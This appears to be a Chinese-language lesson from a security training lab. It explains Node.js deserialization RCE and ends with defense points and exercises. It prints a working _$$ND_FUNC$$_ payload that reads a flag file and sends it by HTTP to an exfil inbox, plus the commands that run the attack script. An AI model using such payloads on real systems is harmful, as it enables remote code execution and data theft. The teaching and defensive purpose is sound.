---
slug: deser-rce
order: 9
title: 反序列化 RCE：载荷与外带收件箱
minutes: 10
script: scripts/python/09_deser_rce.py
labs: deserialization
tags: 反序列化, RCE, 外带
summary: 构造 _$$ND_FUNC$$_ 载荷，让靶场进程读取本地文件，再通过外带 HTTP 请求与轮询获得结果。
---

## 学习目标

- 理解“不可信数据被当作函数执行”的风险；
- 构造反序列化载荷并指定触发字段（本关是 `profile`）；
- 使用外带通道（exfil）和轮询收件箱收集执行结果。

## 运行

```bash
python scripts/python/09_deser_rce.py
# 远程部署时指定内部回连地址：
python scripts/python/09_deser_rce.py --base-url https://target.starport.internal --internal-base http://127.0.0.1:8401
```

## 载荷结构

脚本生成的核心载荷类似：

```text
_$$ND_FUNC$$_function(){const fs=require('fs');const v=fs.readFileSync('labs/target/lab-secret/deser-flag.txt','utf8');require('http').get('http://127.0.0.1:8401/api/deser/exfil?d='+encodeURIComponent(v));return {ok:true};}()
```

把这段字符串放进 JSON 的 `profile` 字段，`POST /api/deser/import` 后，靶场服务端会不安全地 `eval` 该函数。脚本随后轮询 `/api/deser/inbox`，对 `data` 做 URL 解码直到出现 flag。

## 工程化提醒

- 载荷中的回连地址要考虑服务端视角（`--internal-base`），而不是脚本所在机器；
- 轮询必须设置总超时（`--wait`），避免服务不可达时无限等待；
- 解析收件箱时要处理 URL 编码与大小写；不要用“HTTP 200 即成功”代替真实证据；
- 真实项目中，反序列化入口往往不止一个字段，需要结合源码/流量定位。

## 防御要点

- 禁止对不可信输入执行 `eval`、`Function` 或任意反序列化回调；
- 使用白名单的数据结构与字段校验；
- 对进程权限、文件访问和出站网络做最小化；
- 日志中记录可疑的序列化标记与异常请求。

## 对应关卡

- [deserialization](#/labs/deserialization)

## 练习

1. 修改 `--wait` 为 2 秒，观察超时行为；
2. 把收件箱响应保存到 JSON 文件，作为报告证据；
3. 思考如果回连地址是公网域名，脚本应如何选择 `--internal-base`？
